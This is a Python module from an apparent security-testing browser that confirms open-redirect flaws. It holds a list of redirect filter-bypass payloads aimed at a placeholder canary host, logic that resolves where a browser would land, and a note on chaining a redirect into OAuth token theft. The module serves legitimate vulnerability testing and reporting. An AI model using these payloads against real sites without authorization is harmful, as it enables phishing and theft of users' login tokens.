#------------------------------------------------------------------------------
# Wyrm — wyrm/security/openredirect.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""Open-redirect confirmation — turn a *suspected* unvalidated redirect into a reproducible proof.

The scanner's ``OpenRedirect`` check flags a parameter that lands in a ``Location`` header. This promotes that
to a confirmed, one-click PoC the way a bug hunter does: pick the redirect parameter, fire a curated set of
**bypass payloads** that each carry a unique canary host, then decide — the browser's own way — where each
response would actually send a victim. A payload whose destination host is the canary (not the target's own
host) is a confirmed open redirect, ranked by the technique that beat the filter.

Why it matters for triage: an open redirect chains into OAuth/SSO token theft (``redirect_uri``), SSRF, and
phishing — so the PoC records the exact request and the resolved destination, ready to paste into a report.

Pure logic (no Qt, no network): this builds payloads and resolves destinations the way a browser would; the
panel sends the requests and reads the ``Location`` / refresh / body sink. Fully unit-tested.
"""
from __future__ import annotations

import re
from urllib.parse import urlsplit

#: Parameter names that commonly carry a post-action redirect target (seed the UI's suggestions).
REDIRECT_PARAMS = (
    "url", "next", "redirect", "redirect_uri", "redirect_url", "redir", "return", "returnUrl",
    "return_url", "returnTo", "return_to", "dest", "destination", "continue", "continueTo",
    "goto", "go", "target", "to", "out", "view", "image_url", "callback", "checkout_url",
    "rurl", "u", "link", "forward", "forward_url", "success_url", "cancel_url", "back",
)


def canary_host(token: str) -> str:
    """A unique, obviously-external canary host for a run. Using a real-looking attacker domain with the token as
    a label keeps each proof's destination distinguishable in logs and reports."""
    t = re.sub(r"[^a-z0-9]", "", (token or "x").lower()) or "x"
    return f"{t}.wyrm-redirect.example"


def payloads(canary: str, target_host: str = "target.example") -> list[dict]:
    """Curated open-redirect bypass payloads, each sending a victim to ``canary`` if the filter is beaten.

    Returns ``[{"technique", "payload"}]``. ``target_host`` is only used by the userinfo/confusion tricks that
    embed the real host to fool a naive allowlist."""
    c = canary
    th = target_host or "target.example"
    items = [
        ("absolute",            f"https://{c}"),
        ("scheme-relative //",  f"//{c}"),
        ("backslash /\\",       f"/\\{c}"),
        ("backslash \\\\",      f"\\\\{c}"),
        ("single-slash",        f"https:/{c}"),
        ("whitespace-break",    f"/\t/{c}"),
        ("userinfo @",          f"https://{th}@{c}"),
        ("userinfo no-scheme",  f"//{th}@{c}"),
        ("fragment confusion",  f"https://{c}#{th}"),
        ("question confusion",  f"https://{c}?{th}"),
        ("triple-slash",        f"///{c}"),
        ("dot-prefix",          f"https://{c}/.{th}"),
    ]
    return [{"technique": t, "payload": p} for t, p in items]


def _host_of(netloc: str) -> str:
    """Host from a netloc, dropping any ``user:pass@`` and ``:port`` — the way a browser decides the origin."""
    if "@" in netloc:
        netloc = netloc.rsplit("@", 1)[1]   # last @ wins: userinfo is everything before it
    # strip port (but keep IPv6 brackets intact)
    if netloc.startswith("["):
        return netloc                          # IPv6 literal — leave as-is for our purposes
    return netloc.split(":", 1)[0].lower()


def destination_host(location: str, base_url: str) -> str:
    """Where would a browser actually go, given a ``Location`` value and the request's ``base_url``?

    Mirrors the quirks attackers rely on: backslashes are treated as forward slashes, ``//host`` and
    ``///host`` are scheme-relative (off-origin), ``scheme:/host`` (single slash) resolves to ``host`` in
    major browsers, userinfo (``a@b``) resolves to ``b``, and a plain relative path stays on the base host.
    Returns the lowercased destination host (empty string if it can't be determined)."""
    loc = (location or "").strip()
    base_host = _host_of(urlsplit(base_url).netloc) if base_url else ""
    if not loc:
        return ""
    norm = loc.replace("\\", "/")              # browsers fold backslashes to slashes
    # absolute with scheme: http://host or http:/host (single slash quirk)
    m = re.match(r"^[a-zA-Z][a-zA-Z0-9+.\-]*:/{1,}([^/?#]+)", norm)
    if m:
        return _host_of(m.group(1))
    # scheme-relative: //host, ///host (collapse leading slashes, then host is the first segment)
    if norm.startswith("//"):
        rest = norm.lstrip("/")
        seg = re.split(r"[/?#]", rest, maxsplit=1)[0]
        return _host_of(seg) if seg else base_host
    # relative path (/path, path, ?q, #f): stays on the base origin
    return base_host


def classify(location: str, base_url: str, canary: str) -> dict:
    """Decide whether a single response is an open redirect to the canary.

    Returns ``{"dest", "offsite", "confirmed"}``: ``dest`` = resolved destination host, ``offsite`` = it left
    the target's own host, ``confirmed`` = it is (a subdomain of) the canary host."""
    dest = destination_host(location, base_url)
    base_host = _host_of(urlsplit(base_url).netloc) if base_url else ""
    can = (canary or "").lower()
    offsite = bool(dest) and dest != base_host
    confirmed = bool(dest) and (dest == can or dest.endswith("." + can))
    return {"dest": dest, "offsite": offsite, "confirmed": confirmed}


# --------------------------------------------------------------------------------------------------
# Body-based sinks: some apps redirect from a <meta refresh> or a JavaScript location assignment rather than a
# 3xx Location header. We extract the URL those would navigate to, then run it through the same classifier.
# --------------------------------------------------------------------------------------------------

_META_RE = re.compile(r"""<meta[^>]+http-equiv=['"]?refresh['"]?[^>]+content=['"]?\s*\d+\s*;\s*url=([^'">\s]+)""",
                      re.I)
_JS_RE = re.compile(r"""(?:location\.(?:href|replace|assign)\s*(?:=|\()\s*|location\s*=\s*)['"]([^'"]+)['"]""",
                    re.I)


def body_redirect_targets(body: str) -> list[str]:
    """URLs a page would client-side-redirect to: ``<meta http-equiv=refresh>`` and ``location.*`` assignments."""
    if not body:
        return []
    out = []
    for m in _META_RE.finditer(body):
        out.append(m.group(1).strip())
    for m in _JS_RE.finditer(body):
        out.append(m.group(1).strip())
    return out


def find_sink(status: int, headers: dict, body: str, base_url: str, canary: str) -> dict | None:
    """Confirm an open redirect from a full response. Checks, in order, the ``Location`` header (on a 3xx),
    a ``Refresh`` header, then body ``<meta refresh>`` / JS sinks. Returns the first confirmed hit as
    ``{"sink", "location", "dest", "technique"?}`` or None."""
    h = {str(k).lower(): v for k, v in (headers or {}).items()}
    # 3xx Location
    loc = h.get("location")
    if loc and 300 <= int(status or 0) < 400:
        c = classify(loc, base_url, canary)
        if c["confirmed"]:
            return {"sink": "Location header", "location": loc, "dest": c["dest"]}
    # Refresh header: "0; url=..."
    refresh = h.get("refresh")
    if refresh and "url=" in refresh.lower():
        url = refresh.split("url=", 1)[1].strip().strip("'\"")
        c = classify(url, base_url, canary)
        if c["confirmed"]:
            return {"sink": "Refresh header", "location": url, "dest": c["dest"]}
    # body-based
    for url in body_redirect_targets(body):
        c = classify(url, base_url, canary)
        if c["confirmed"]:
            return {"sink": "meta/JS body redirect", "location": url, "dest": c["dest"]}
    return None


def chaining_note(param: str) -> str:
    """How this open redirect escalates — tuned to the parameter when it's an OAuth/SSO one."""
    p = (param or "").lower()
    if p in ("redirect_uri", "redirecturl", "callback", "return_to", "returnto"):
        return ("This is an OAuth/SSO redirect parameter — an open redirect here can steal the auth code/token "
                "by bouncing the victim (and the code in the URL) to your host. Highest-value chain.")
    return ("Chains into phishing (trusted domain → attacker page), OAuth token theft where a redirect param is "
            "reused, and sometimes SSRF/XSS (javascript: sinks). Report with the exact request and destination.")


def verdict(confirmed: bool, offsite: bool = False) -> dict:
    """Overall verdict for the run: confirmed open redirect, an off-site-but-not-canary case, or nothing."""
    if confirmed:
        return {"confirmed": True,
                "detail": "Confirmed open redirect — the response sends a victim to the canary host. The "
                          "parameter is reflected into a redirect sink without validation."}
    if offsite:
        return {"confirmed": False,
                "detail": "The redirect left the target's host but not to the canary — likely a fixed external "
                          "redirect, not attacker-controlled. Try another payload/technique."}
    return {"confirmed": False,
            "detail": "No off-site redirect — the parameter is validated or not used as a redirect target. Try "
                      "another parameter or injection technique."}
